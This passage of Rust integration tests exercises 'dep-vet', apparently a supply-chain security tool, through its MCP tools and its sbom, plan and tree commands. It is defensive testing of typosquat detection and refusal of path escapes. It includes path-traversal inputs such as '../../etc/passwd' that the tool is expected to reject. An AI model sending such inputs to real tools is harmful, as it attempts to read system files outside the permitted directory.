    let response = mcp_read(&mut reader);
    let resources = response["result"]["resources"].as_array().unwrap();
    assert_eq!(resources.len(), 2);
    assert_eq!(resources[0]["mimeType"], "text/markdown");

    mcp_send(
        &mut stdin,
        serde_json::json!({
            "jsonrpc": "2.0", "id": 4, "method": "resources/read",
            "params": {"uri": "dep-vet://docs/exit-codes"}
        }),
    );
    let response = mcp_read(&mut reader);
    assert!(
        response["result"]["contents"][0]["text"]
            .as_str()
            .unwrap()
            .contains("Exit 3")
    );

    drop(stdin);
    let _ = child.wait();
}

fn mcp_call(
    stdin: &mut std::process::ChildStdin,
    reader: &mut std::io::BufReader<std::process::ChildStdout>,
    id: u64,
    name: &str,
    arguments: serde_json::Value,
) -> serde_json::Value {
    mcp_send(
        stdin,
        serde_json::json!({
            "jsonrpc": "2.0", "id": id, "method": "tools/call",
            "params": {"name": name, "arguments": arguments}
        }),
    );
    mcp_read(reader)
}

#[test]
fn mcp_vet_package_returns_a_structured_verdict() {
    let package = PackageFixture::clean("expresss");
    let registry = registry_with(&[package], None);
    let (mut child, mut stdin, mut reader) = mcp_session(&registry);
    mcp_initialize(&mut stdin, &mut reader);

    let response = mcp_call(
        &mut stdin,
        &mut reader,
        2,
        "vet_package",
        serde_json::json!({"ecosystem": "npm", "name": "expresss"}),
    );
    let result = &response["result"];
    assert_eq!(result["isError"], false);
    assert_eq!(result["structuredContent"]["exit_code"], 2);
    assert!(
        result["structuredContent"]["packages"][0]["findings"]
            .as_array()
            .unwrap()
            .iter()
            .any(|finding| finding["id"] == "typosquat"),
        "{response}"
    );
    assert!(
        result["content"][0]["text"]
            .as_str()
            .unwrap()
            .contains("typosquat")
    );

    drop(stdin);
    let _ = child.wait();
}

#[test]
fn mcp_rejects_bad_tool_arguments_and_unknown_tools() {
    let registry = registry_with(&[], None);
    let (mut child, mut stdin, mut reader) = mcp_session(&registry);
    mcp_initialize(&mut stdin, &mut reader);

    let response = mcp_call(
        &mut stdin,
        &mut reader,
        2,
        "vet_package",
        serde_json::json!({"ecosystem": "nope", "name": "x"}),
    );
    assert_eq!(response["error"]["code"], -32602, "{response}");

    let response = mcp_call(
        &mut stdin,
        &mut reader,
        3,
        "vet_package",
        serde_json::json!({"ecosystem": "npm"}),
    );
    assert_eq!(response["error"]["code"], -32602, "{response}");

    let response = mcp_call(
        &mut stdin,
        &mut reader,
        4,
        "vet_command",
        serde_json::json!({"command": "x".repeat(70 * 1024)}),
    );
    assert_eq!(response["error"]["code"], -32602, "{response}");

    let response = mcp_call(
        &mut stdin,
        &mut reader,
        5,
        "not_a_tool",
        serde_json::json!({}),
    );
    assert_eq!(response["error"]["code"], -32602, "{response}");

    drop(stdin);
    let _ = child.wait();
}

#[test]
fn mcp_vet_command_reports_unchecked_installs() {
    let registry = registry_with(&[], None);
    let (mut child, mut stdin, mut reader) = mcp_session(&registry);
    mcp_initialize(&mut stdin, &mut reader);

    let response = mcp_call(
        &mut stdin,
        &mut reader,
        2,
        "vet_command",
        serde_json::json!({"command": "npm install"}),
    );
    assert_eq!(response["result"]["structuredContent"]["exit_code"], 3);
    assert_eq!(response["result"]["isError"], true);
    assert!(
        response["result"]["content"][0]["text"]
            .as_str()
            .unwrap()
            .contains("not checked")
    );

    drop(stdin);
    let _ = child.wait();
}

/// A whole-lockfile audit from an agent is the CLI audit, package for
/// package, not a second implementation.
/// Both scanners work through MCP, and a path outside the working directory
/// is refused before anything is read.
#[test]
fn mcp_scanners_scan_and_refuse_a_path_escape() {
    let repo = Repo::new();
    std::fs::create_dir_all(repo.path().join(".github/workflows")).unwrap();
    std::fs::write(
        repo.path().join(".github/workflows/ci.yml"),
        "on: push\njobs:\n  b:\n    steps:\n      - uses: actions/checkout@v4\n",
    )
    .unwrap();
    std::fs::write(
        repo.path().join(".mcp.json"),
        r#"{"mcpServers":{"s":{"command":"server","args":["--token","abc123"]}}}"#,
    )
    .unwrap();

    let registry = registry_with(&[], None);
    let (mut child, mut stdin, mut reader) = mcp_session_in(&registry, Some(repo.path()));
    mcp_initialize(&mut stdin, &mut reader);

    let workflows = mcp_call(
        &mut stdin,
        &mut reader,
        2,
        "scan_workflows",
        serde_json::json!({"path": ".github/workflows"}),
    );
    assert!(
        !workflows["result"]["structuredContent"]["findings"]
            .as_array()
            .unwrap()
            .is_empty(),
        "{workflows}"
    );

    let config = mcp_call(
        &mut stdin,
        &mut reader,
        3,
        "scan_mcp_config",
        serde_json::json!({"path": ".mcp.json"}),
    );
    assert!(
        !config["result"]["structuredContent"]["findings"]
            .as_array()
            .unwrap()
            .is_empty(),
        "{config}"
    );

    let escape = mcp_call(
        &mut stdin,
        &mut reader,
        4,
        "scan_workflows",
        serde_json::json!({"path": "../.."}),
    );
    assert!(escape["error"].is_object(), "{escape}");

    let _ = child.kill();
    let _ = child.wait();
}

#[test]
fn mcp_vet_manifest_audits_package_json_and_refuses_escapes() {
    let repo = Repo::new();
    repo.write(
        "package.json",
        r#"{"dependencies": {"mcp-manifest-pkg": "^1.0.0"}}"#,
    );
    let package = PackageFixture::clean("mcp-manifest-pkg");
    let registry = registry_with(&[package], None);
    let (mut child, mut stdin, mut reader) = mcp_session_in(&registry, Some(repo.path()));
    mcp_initialize(&mut stdin, &mut reader);

    let response = mcp_call(
        &mut stdin,
        &mut reader,
        2,
        "vet_manifest",
        serde_json::json!({"manifest": "package.json"}),
    );
    let result = &response["result"];
    assert_eq!(result["isError"], false, "{response}");
    let structured = &result["structuredContent"];
    assert_eq!(structured["kind"], "manifest");
    assert!(
        structured["manifest"]
            .as_str()
            .unwrap()
            .ends_with("package.json"),
        "{response}"
    );
    assert_eq!(structured["packages"][0]["name"], "mcp-manifest-pkg");
    assert_eq!(structured["exit_code"], 0);
    assert!(
        result["content"][0]["text"]
            .as_str()
            .unwrap()
            .contains("manifest dependencies resolved")
    );

    let escape = mcp_call(
        &mut stdin,
        &mut reader,
        3,
        "vet_manifest",
        serde_json::json!({"manifest": "../package.json"}),
    );
    assert!(escape["error"].is_object(), "{escape}");

    repo.write("Cargo.toml", "[package]\nname = \"not-a-manifest\"\n");
    let wrong = mcp_call(
        &mut stdin,
        &mut reader,
        4,
        "vet_manifest",
        serde_json::json!({"manifest": "Cargo.toml"}),
    );
    assert_eq!(wrong["error"]["code"], -32602, "{wrong}");

    let response = mcp_call(
        &mut stdin,
        &mut reader,
        5,
        "vet_manifest",
        serde_json::json!({}),
    );
    assert_eq!(response["error"]["code"], -32602, "{response}");

    let _ = child.kill();
    let _ = child.wait();
}

#[test]
fn mcp_vet_lockfile_returns_every_package() {
    let repo = Repo::new();
    repo.write(
        "package-lock.json",
        &lockfile_json(&[("mcp-pkg", "1.0.0"), ("mcp-two", "1.0.0")]),
    );
    let registry = registry_with(
        &[
            PackageFixture::clean("mcp-pkg"),
            PackageFixture::clean("mcp-two"),
        ],
        None,
    );
    let (mut child, mut stdin, mut reader) = mcp_session_in(&registry, Some(repo.path()));
    mcp_initialize(&mut stdin, &mut reader);
    mcp_send(
        &mut stdin,
        serde_json::json!({
            "jsonrpc": "2.0", "id": 2, "method": "tools/call",
            "params": {"name": "vet_lockfile", "arguments": {"lockfile": "package-lock.json"}}
        }),
    );
    let response = mcp_read(&mut reader);
    let structured = &response["result"]["structuredContent"];
    assert_eq!(structured["kind"], "audit");
    let names: Vec<&str> = structured["packages"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|package| package["name"].as_str())
        .collect();
    assert_eq!(names, vec!["mcp-pkg", "mcp-two"]);
    let _ = child.kill();
    let _ = child.wait();
}

#[test]
fn mcp_vet_lockfile_change_audits_added_packages() {
    use std::process::Command as Process;
    let directory = tempfile::tempdir().unwrap();
    let lock = directory.path().join("package-lock.json");
    std::fs::write(
        &lock,
        r#"{"lockfileVersion":3,"packages":{"":{"name":"app"}}}"#,
    )
    .unwrap();
    let git = |args: &[&str]| {
        let status = Process::new("git")
            .args(args)
            .current_dir(directory.path())
            .status()
            .unwrap();
        assert!(status.success(), "git {args:?}");
    };
    git(&["init", "-q"]);
    git(&["add", "."]);
    git(&[
        "-c",
        "user.email=test@example.test",
        "-c",
        "user.name=test",
        "commit",
        "-qm",
        "base",
    ]);
    std::fs::write(
        &lock,
        r#"{"lockfileVersion":3,"packages":{"":{"name":"app"},"node_modules/expresss":{"version":"1.0.0"}}}"#,
    )
    .unwrap();

    let package = PackageFixture::clean("expresss");
    let registry = registry_with(&[package], None);
    let (mut child, mut stdin, mut reader) = mcp_session_in(&registry, Some(directory.path()));
    mcp_initialize(&mut stdin, &mut reader);

    let response = mcp_call(
        &mut stdin,
        &mut reader,
        2,
        "vet_lockfile_change",
        serde_json::json!({"lockfile": "package-lock.json"}),
    );
    assert_eq!(response["result"]["isError"], false, "{response}");
    assert_eq!(
        response["result"]["structuredContent"]["exit_code"], 2,
        "{response}"
    );

    drop(stdin);
    let _ = child.wait();
}

/// Repo-pointer variables a surrounding git process (a hook exports
/// `GIT_DIR`) would otherwise let override discovery from the temp repo,
/// mutating the hook's repository instead. Mirrors `GIT_ENV_TO_CLEAR`
/// in src/lockfile.rs.
const GIT_ENV_TO_CLEAR: &[&str] = &[
    "GIT_ALTERNATE_OBJECT_DIRECTORIES",
    "GIT_COMMON_DIR",
    "GIT_DIR",
    "GIT_INDEX_FILE",
    "GIT_NAMESPACE",
    "GIT_OBJECT_DIRECTORY",
    "GIT_PREFIX",
    "GIT_WORK_TREE",
];

fn git_command(directory: &std::path::Path) -> std::process::Command {
    let mut command = std::process::Command::new("git");
    command.current_dir(directory);
    for variable in GIT_ENV_TO_CLEAR {
        command.env_remove(variable);
    }
    command
}

fn git_lock_repo(name: &str, base: &str, working: &str) -> tempfile::TempDir {
    let directory = tempfile::tempdir().unwrap();
    let lock = directory.path().join(name);
    std::fs::write(&lock, base).unwrap();
    let git = |args: &[&str]| {
        let status = git_command(directory.path()).args(args).status().unwrap();
        assert!(status.success(), "git {args:?}");
    };
    git(&["init", "-q"]);
    git(&["add", "."]);
    git(&[
        "-c",
        "user.email=test@example.test",
        "-c",
        "user.name=test",
        "commit",
        "-qm",
        "base",
    ]);
    std::fs::write(&lock, working).unwrap();
    directory
}

#[test]
fn mcp_lockfile_change_ignores_unchanged_and_removed_packages() {
    let unchanged = r#"{"lockfileVersion":3,"packages":{"":{"name":"app"},"node_modules/keep":{"version":"1.0.0"}}}"#;
    let directory = git_lock_repo("package-lock.json", unchanged, unchanged);
    let registry = registry_with(&[], None);
    let (mut child, mut stdin, mut reader) = mcp_session_in(&registry, Some(directory.path()));
    mcp_initialize(&mut stdin, &mut reader);
    let response = mcp_call(
        &mut stdin,
        &mut reader,
        2,
        "vet_lockfile_change",
        serde_json::json!({"lockfile": "package-lock.json"}),
    );
    assert_eq!(
        response["result"]["structuredContent"]["packages"],
        serde_json::json!([])
    );
    assert_eq!(response["result"]["structuredContent"]["exit_code"], 0);
    assert_eq!(response["result"]["isError"], false);
    drop(stdin);
    let _ = child.wait();

    let base = r#"{"lockfileVersion":3,"packages":{"":{"name":"app"},"node_modules/gone":{"version":"1.0.0"}}}"#;
    let empty = r#"{"lockfileVersion":3,"packages":{"":{"name":"app"}}}"#;
    let directory = git_lock_repo("package-lock.json", base, empty);
    let (mut child, mut stdin, mut reader) = mcp_session_in(&registry, Some(directory.path()));
    mcp_initialize(&mut stdin, &mut reader);
    let response = mcp_call(
        &mut stdin,
        &mut reader,
        3,
        "vet_lockfile_change",
        serde_json::json!({"lockfile": "package-lock.json"}),
    );
    assert_eq!(
        response["result"]["structuredContent"]["packages"],
        serde_json::json!([])
    );
    assert_eq!(response["result"]["structuredContent"]["exit_code"], 0);
    drop(stdin);
    let _ = child.wait();

    let empty_lock = r#"{"lockfileVersion":3,"packages":{"":{"name":"app"}}}"#;
    let directory = git_lock_repo("package-lock.json", empty_lock, empty_lock);
    let (mut child, mut stdin, mut reader) = mcp_session_in(&registry, Some(directory.path()));
    mcp_initialize(&mut stdin, &mut reader);
    let response = mcp_call(
        &mut stdin,
        &mut reader,
        4,
        "vet_lockfile_change",
        serde_json::json!({"lockfile": "package-lock.json"}),
    );
    assert_eq!(
        response["result"]["structuredContent"]["packages"],
        serde_json::json!([])
    );
    assert_eq!(response["result"]["structuredContent"]["exit_code"], 0);
    drop(stdin);
    let _ = child.wait();
}

#[test]
fn mcp_lockfile_change_audits_a_version_change_as_new() {
    let base = r#"{"lockfileVersion":3,"packages":{"":{"name":"app"},"node_modules/pkg":{"version":"1.0.0"}}}"#;
    let working = r#"{"lockfileVersion":3,"packages":{"":{"name":"app"},"node_modules/pkg":{"version":"1.1.0"}}}"#;
    let directory = git_lock_repo("package-lock.json", base, working);
    let package = PackageFixture {
        version: "1.1.0",
        ..PackageFixture::clean("pkg")
    };
    let registry = registry_with(&[package], None);
    let (mut child, mut stdin, mut reader) = mcp_session_in(&registry, Some(directory.path()));
    mcp_initialize(&mut stdin, &mut reader);
    let response = mcp_call(
        &mut stdin,
        &mut reader,
        2,
        "vet_lockfile_change",
        serde_json::json!({"lockfile": "package-lock.json"}),
    );
    let packages = response["result"]["structuredContent"]["packages"]
        .as_array()
        .unwrap();
    assert_eq!(packages.len(), 1, "{response}");
    assert_eq!(packages[0]["version"], "1.1.0");
    assert_eq!(packages[0]["ecosystem"], "npm");
    drop(stdin);
    let _ = child.wait();
}

#[test]
fn mcp_lockfile_change_audits_jsr_entries() {
    let base = r#"{"version":"5","jsr":{},"npm":{"chalk@5.3.0":{"integrity":"sha512-x"}}}"#;
    let working = r#"{"version":"5","jsr":{"@std/assert@1.0.0":{"integrity":"abc"}},"npm":{"chalk@5.3.0":{"integrity":"sha512-x"}}}"#;
    let directory = git_lock_repo("deno.lock", base, working);
    let chalk = PackageFixture {
        version: "5.3.0",
        ..PackageFixture::clean("chalk")
    };
    let mut routes = HashMap::new();
    routes.insert(chalk.route(), (200, chalk.to_json()));
    jsr_routes(&mut routes);
    let registry = MockRegistry::start(routes);
    let (mut child, mut stdin, mut reader) = mcp_session_in(&registry, Some(directory.path()));
    mcp_initialize(&mut stdin, &mut reader);
    let response = mcp_call(
        &mut stdin,
        &mut reader,
        2,
        "vet_lockfile_change",
        serde_json::json!({"lockfile": "deno.lock"}),
    );
    let packages = response["result"]["structuredContent"]["packages"]
        .as_array()
        .unwrap();
    assert_eq!(packages.len(), 1, "{response}");
    assert_eq!(packages[0]["name"], "@std/assert");
    assert_eq!(packages[0]["ecosystem"], "jsr");
    drop(stdin);
    let _ = child.wait();
}

#[test]
fn mcp_lockfile_change_reports_malformed_and_partial_inputs() {
    let base = r#"{"lockfileVersion":3,"packages":{"":{"name":"app"}}}"#;
    let directory = git_lock_repo("package-lock.json", base, "{not json");
    let registry = registry_with(&[], None);
    let (mut child, mut stdin, mut reader) = mcp_session_in(&registry, Some(directory.path()));
    mcp_initialize(&mut stdin, &mut reader);
    let response = mcp_call(
        &mut stdin,
        &mut reader,
        2,
        "vet_lockfile_change",
        serde_json::json!({"lockfile": "package-lock.json"}),
    );
    assert_eq!(response["error"]["code"], -32603, "{response}");
    drop(stdin);
    let _ = child.wait();

    let directory = git_lock_repo("requirements.txt", "", "requests==2.31.0\nunpinned\n");
    let (mut child, mut stdin, mut reader) = mcp_session_in(&registry, Some(directory.path()));
    mcp_initialize(&mut stdin, &mut reader);
    let response = mcp_call(
        &mut stdin,
        &mut reader,
        3,
        "vet_lockfile_change",
        serde_json::json!({"lockfile": "requirements.txt"}),
    );
    assert_eq!(response["result"]["isError"], true, "{response}");
    assert_eq!(response["result"]["structuredContent"]["exit_code"], 3);
    assert!(
        !response["result"]["structuredContent"]["errors"]
            .as_array()
            .unwrap()
            .is_empty(),
        "{response}"
    );
    assert!(
        response["result"]["structuredContent"]["error_details"][0]["package"].is_string(),
        "{response}"
    );
    drop(stdin);
    let _ = child.wait();
}

#[test]
fn mcp_refuses_lockfiles_outside_the_working_directory() {
    let registry = registry_with(&[], None);
    let (mut child, mut stdin, mut reader) = mcp_session(&registry);
    mcp_initialize(&mut stdin, &mut reader);

    let response = mcp_call(
        &mut stdin,
        &mut reader,
        2,
        "vet_lockfile_change",
        serde_json::json!({"lockfile": "../../etc/passwd"}),
    );
    assert_eq!(response["error"]["code"], -32602, "{response}");

    drop(stdin);
    let _ = child.wait();
}

#[test]
fn mcp_print_config_is_ready_to_paste() {
    let output = dep_vet()
        .args(["mcp", "--print-config"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let output = String::from_utf8(output).unwrap();
    assert!(output.contains("\"mcpServers\""), "{output}");
    assert!(output.contains("\"dep-vet\""), "{output}");
    assert!(output.contains("claude mcp add dep-vet"), "{output}");
    assert!(output.contains(" mcp"), "{output}");
}

fn write_lockfile(directory: &tempfile::TempDir, body: &str) -> std::path::PathBuf {
    let path = directory.path().join("package-lock.json");
    std::fs::write(&path, body).unwrap();
    path
}

fn sbom_lockfile() -> String {
    use base64::Engine as _;
    use sha2::Digest as _;

    let digest = base64::engine::general_purpose::STANDARD.encode(sha2::Sha512::digest(b"hello"));
    format!(
        r#"{{
          "name": "app",
          "version": "1.0.0",
          "lockfileVersion": 3,
          "packages": {{
            "": {{"name": "app", "version": "1.0.0", "dependencies": {{"a": "^1"}}}},
            "node_modules/a": {{
              "version": "1.0.0",
              "integrity": "sha512-{digest}",
              "dependencies": {{"b": "^2"}}
            }},
            "node_modules/b": {{"version": "2.0.0"}}
          }}
        }}"#
    )
}

#[test]
fn sbom_emits_cyclonedx_with_purls_hashes_and_edges() {
    let directory = tempfile::tempdir().unwrap();
    let lock = directory.path().join("package-lock.json");
    std::fs::write(&lock, sbom_lockfile()).unwrap();

    let output = dep_vet()
        .args(["sbom", lock.to_str().unwrap(), "--format", "cyclonedx"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["bomFormat"], "CycloneDX");
    assert_eq!(value["specVersion"], "1.5");
    assert_eq!(value["metadata"]["component"]["name"], "app");
    let components = value["components"].as_array().unwrap();
    assert_eq!(components.len(), 2);
    let a = components
        .iter()
        .find(|component| component["name"] == "a")
        .unwrap();
    assert_eq!(a["purl"], "pkg:npm/a@1.0.0");
    assert_eq!(a["hashes"][0]["alg"], "SHA-512");
    assert_eq!(
        a["hashes"][0]["content"].as_str().unwrap().len(),
        128,
        "{value}"
    );
    let dependencies = value["dependencies"].as_array().unwrap();
    assert!(
        dependencies
            .iter()
            .any(|dependency| dependency["ref"] == "dep-vet:project"
                && dependency["dependsOn"] == serde_json::json!(["pkg:npm/a@1.0.0"])),
        "{value}"
    );
    assert!(
        dependencies
            .iter()
            .any(|dependency| dependency["ref"] == "pkg:npm/a@1.0.0"
                && dependency["dependsOn"] == serde_json::json!(["pkg:npm/b@2.0.0"])),
        "{value}"
    );
}

#[test]
fn sbom_emits_spdx_with_project_relationships_and_checksums() {
    let directory = tempfile::tempdir().unwrap();
    let lock = directory.path().join("package-lock.json");
    std::fs::write(&lock, sbom_lockfile()).unwrap();

    let output = dep_vet()
        .args(["sbom", lock.to_str().unwrap(), "--format", "spdx"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["spdxVersion"], "SPDX-2.3");
    assert_eq!(value["dataLicense"], "CC0-1.0");
    assert!(
        value["documentNamespace"]
            .as_str()
            .unwrap()
            .starts_with("https://github.com/nassih-yassine/Dep-Vet/sbom/"),
        "{value}"
    );
    let packages = value["packages"].as_array().unwrap();
    assert_eq!(packages.len(), 3);
    let a = packages
        .iter()
        .find(|package| package["name"] == "a")
        .unwrap();
    assert_eq!(a["checksums"][0]["algorithm"], "SHA512");
    assert_eq!(a["externalRefs"][0]["referenceLocator"], "pkg:npm/a@1.0.0");
    let relationships = value["relationships"].as_array().unwrap();
    assert!(
        relationships.iter().any(|relationship| {
            relationship["relationshipType"] == "DESCRIBES"
                && relationship["relatedSpdxElement"] == "SPDXRef-Project"
        }),
        "{value}"
    );
    assert!(
        relationships
            .iter()
            .filter(|relationship| relationship["relationshipType"] == "DEPENDS_ON")
            .count()
            >= 2,
        "{value}"
    );
}

#[test]
fn sbom_writes_to_a_file_and_leaves_stdout_empty() {
    let directory = tempfile::tempdir().unwrap();
    let lock = directory.path().join("package-lock.json");
    std::fs::write(&lock, sbom_lockfile()).unwrap();

    dep_vet()
        .args([
            "sbom",
            lock.to_str().unwrap(),
            "--format",
            "spdx",
            "-o",
            "bom.json",
        ])
        .current_dir(directory.path())
        .assert()
        .code(0)
        .stdout(predicate::str::is_empty());
    let body = std::fs::read_to_string(directory.path().join("bom.json")).unwrap();
    let value: serde_json::Value = serde_json::from_str(&body).unwrap();
    assert_eq!(value["spdxVersion"], "SPDX-2.3");
}

#[test]
fn sbom_supports_a_non_npm_lockfile_without_claiming_edges() {
    let directory = tempfile::tempdir().unwrap();
    let lock = directory.path().join("Cargo.lock");
    std::fs::write(
        &lock,
        "version = 3\n\n[[package]]\nname = \"serde\"\nversion = \"1.0.0\"\nsource = \"registry+https://github.com/rust-lang/crates.io-index\"\n",
    )
    .unwrap();

    let output = dep_vet()
        .args(["sbom", lock.to_str().unwrap(), "--format", "cyclonedx"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    let components = value["components"].as_array().unwrap();
    assert!(
        components
            .iter()
            .any(|component| component["purl"] == "pkg:cargo/serde@1.0.0"),
        "{value}"
    );
    assert!(
        value["dependencies"].as_array().unwrap().is_empty(),
        "{value}"
    );
}

fn plan_version(
    dependencies: &[(&str, &str)],
    optional: &[(&str, &str)],
    peer: &[(&str, &str)],
) -> String {
    let map = |pairs: &[(&str, &str)]| {
        pairs
            .iter()
            .map(|(name, range)| format!("\"{name}\":\"{range}\""))
            .collect::<Vec<_>>()
            .join(",")
    };
    format!(
        r#"{{"dependencies":{{{}}},"optionalDependencies":{{{}}},"peerDependencies":{{{}}}}}"#,
        map(dependencies),
        map(optional),
        map(peer)
    )
}

fn plan_doc(latest: &str, versions: &[(&str, String)]) -> String {
    let body = versions
        .iter()
        .map(|(version, document)| format!("\"{version}\":{document}"))
        .collect::<Vec<_>>()
        .join(",");
    format!(r#"{{"dist-tags":{{"latest":"{latest}"}},"versions":{{{body}}}}}"#)
}

#[test]
fn plan_resolves_ranges_dependencies_and_optional_peers() {
    let registry = MockRegistry::start_with(|_base| {
        let mut routes = HashMap::new();
        routes.insert(
            "/root".to_string(),
            (
                200,
                plan_doc(
                    "2.0.0",
                    &[
                        ("1.0.0", plan_version(&[("a", "^1")], &[], &[])),
                        (
                            "1.1.0",
                            plan_version(&[("a", "^1")], &[("native", "^1")], &[("peer", "^1")]),
                        ),
                        ("2.0.0", plan_version(&[], &[], &[])),
                    ],
                )
                .into_bytes(),
            ),
        );
        routes.insert(
            "/a".to_string(),
            (
                200,
                plan_doc(
                    "1.2.0",
                    &[
                        ("1.0.0", plan_version(&[("b", "^1")], &[], &[])),
                        ("1.2.0", plan_version(&[("b", "^1")], &[], &[])),
                    ],
                )
                .into_bytes(),
            ),
        );
        routes.insert(
            "/b".to_string(),
            (
                200,
                plan_doc("1.0.0", &[("1.0.0", plan_version(&[], &[], &[]))]).into_bytes(),
            ),
        );
        routes.insert(
            "/native".to_string(),
            (
                200,
                plan_doc("1.0.0", &[("1.0.0", plan_version(&[], &[], &[]))]).into_bytes(),
            ),
        );
        routes.insert(
            "/peer".to_string(),
            (
                200,
                plan_doc("1.0.0", &[("1.0.0", plan_version(&[], &[], &[]))]).into_bytes(),
            ),
        );
        routes
    });

    let output = registry
        .command()
        .args(["plan", "npm", "root@^1", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["root"], "root@1.1.0");
    let nodes = value["nodes"].as_array().unwrap();
    assert!(nodes.iter().any(|node| node["id"] == "a@1.2.0"));
    assert!(nodes.iter().any(|node| node["id"] == "b@1.0.0"));
    assert!(
        nodes
            .iter()
            .any(|node| node["id"] == "native@1.0.0" && node["optional"] == true)
    );
    assert!(
        nodes
            .iter()
            .any(|node| node["id"] == "peer@1.0.0" && node["peer"] == true)
    );
    assert!(value["conflicts"].as_array().unwrap().is_empty());
    let edges = value["edges"].as_array().unwrap();
    assert!(edges.iter().any(|edge| edge["kind"] == "optional"));
    assert!(edges.iter().any(|edge| edge["kind"] == "peer"));
    assert!(
        registry
            .requests()
            .iter()
            .all(|path| !path.contains(".tgz")),
        "plan must not download tarballs: {:?}",
        registry.requests()
    );

    registry
        .command()
        .args(["plan", "npm", "root@^1"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("plan: npm/root@1.1.0"))
        .stdout(predicate::str::contains("a@1.2.0"));
}

#[test]
fn plan_reports_multiple_versions_without_failing() {
    let registry = MockRegistry::start_with(|_base| {
        let mut routes = HashMap::new();
        routes.insert(
            "/root".to_string(),
            (
                200,
                plan_doc(
                    "1.0.0",
                    &[("1.0.0", plan_version(&[("a", "^1"), ("c", "^1")], &[], &[]))],
                )
                .into_bytes(),
            ),
        );
        routes.insert(
            "/a".to_string(),
            (
                200,
                plan_doc(
                    "1.0.0",
                    &[("1.0.0", plan_version(&[("b", "^1")], &[], &[]))],
                )
                .into_bytes(),
            ),
        );
        routes.insert(
            "/c".to_string(),
            (
                200,
                plan_doc(
                    "1.0.0",
                    &[("1.0.0", plan_version(&[("b", "^2")], &[], &[]))],
                )
                .into_bytes(),
            ),
        );
        routes.insert(
            "/b".to_string(),
            (
                200,
                plan_doc(
                    "2.0.0",
                    &[
                        ("1.0.0", plan_version(&[], &[], &[])),
                        ("2.0.0", plan_version(&[], &[], &[])),
                    ],
                )
                .into_bytes(),
            ),
        );
        routes
    });

    let output = registry
        .command()
        .args(["plan", "npm", "root", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["conflicts"][0]["name"], "b");
    assert_eq!(
        value["conflicts"][0]["versions"],
        serde_json::json!(["1.0.0", "2.0.0"])
    );
    assert!(
        value["nodes"]
            .as_array()
            .unwrap()
            .iter()
            .any(|node| node["id"] == "b@1.0.0")
    );
    assert!(
        value["nodes"]
            .as_array()
            .unwrap()
            .iter()
            .any(|node| node["id"] == "b@2.0.0")
    );
}

#[test]
fn plan_discloses_unresolved_required_and_optional_edges() {
    let registry = MockRegistry::start_with(|_base| {
        let mut routes = HashMap::new();
        routes.insert(
            "/root".to_string(),
            (
                200,
                plan_doc(
                    "1.0.0",
                    &[(
                        "1.0.0",
                        plan_version(
                            &[("a", "^1"), ("gitdep", "git+https://example.test/repo.git")],
                            &[("native", "^1")],
                            &[],
                        ),
                    )],
                )
                .into_bytes(),
            ),
        );
        routes.insert(
            "/a".to_string(),
            (
                200,
                plan_doc("1.0.0", &[("1.0.0", plan_version(&[], &[], &[]))]).into_bytes(),
            ),
        );
        routes
    });

    let output = registry
        .command()
        .args(["plan", "npm", "root", "--json"])
        .assert()
        .code(3)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    let unresolved = value["unresolved"].as_array().unwrap();
    assert!(
        unresolved
            .iter()
            .any(|entry| entry["name"] == "gitdep" && entry["required"] == true)
    );
    assert!(
        unresolved
            .iter()
            .any(|entry| entry["name"] == "native" && entry["required"] == false)
    );
    assert_eq!(value["exit_code"], 3);
    assert_eq!(value["truncated"], false);
}

#[test]
fn plan_survives_a_dependency_cycle() {
    let registry = MockRegistry::start_with(|_base| {
        let mut routes = HashMap::new();
        routes.insert(
            "/root".to_string(),
            (
                200,
                plan_doc(
                    "1.0.0",
                    &[("1.0.0", plan_version(&[("a", "^1")], &[], &[]))],
                )
                .into_bytes(),
            ),
        );
        routes.insert(
            "/a".to_string(),
            (
                200,
                plan_doc(
                    "1.0.0",
                    &[("1.0.0", plan_version(&[("b", "^1")], &[], &[]))],
                )
                .into_bytes(),
            ),
        );
        routes.insert(
            "/b".to_string(),
            (
                200,
                plan_doc(
                    "1.0.0",
                    &[("1.0.0", plan_version(&[("a", "^1")], &[], &[]))],
                )
                .into_bytes(),
            ),
        );
        routes
    });

    let output = registry
        .command()
        .args(["plan", "npm", "root", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(
        value["nodes"]
            .as_array()
            .unwrap()
            .iter()
            .filter(|node| node["id"] == "a@1.0.0")
            .count(),
        1
    );
    assert!(
        value["edges"]
            .as_array()
            .unwrap()
            .iter()
            .any(|edge| edge["from"] == "b@1.0.0" && edge["to"] == "a@1.0.0")
    );
}

#[test]
fn tree_builds_nested_npm_edges_and_reports_json() {
    let directory = tempfile::tempdir().unwrap();
    let lock = write_lockfile(
        &directory,
        r#"{
          "lockfileVersion": 3,
          "packages": {
            "": {"dependencies": {"a": "^1"}, "devDependencies": {"d": "^1"}},
            "node_modules/a": {"version": "1.0.0", "dependencies": {"b": "^1"}},
            "node_modules/a/node_modules/b": {"version": "2.0.0"},
            "node_modules/b": {"version": "1.0.0"},
            "node_modules/d": {"version": "1.0.0", "dev": true}
          }
        }"#,
    );

    let output = dep_vet()
        .args(["tree", lock.to_str().unwrap(), "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    let edges = value["edges"].as_array().unwrap();
    assert!(
        edges.iter().any(|edge| {
            edge["from"] == "node_modules/a"
                && edge["to"] == "node_modules/a/node_modules/b"
                && edge["kind"] == "normal"
        }),
        "{value}"
    );
    assert!(
        edges
            .iter()
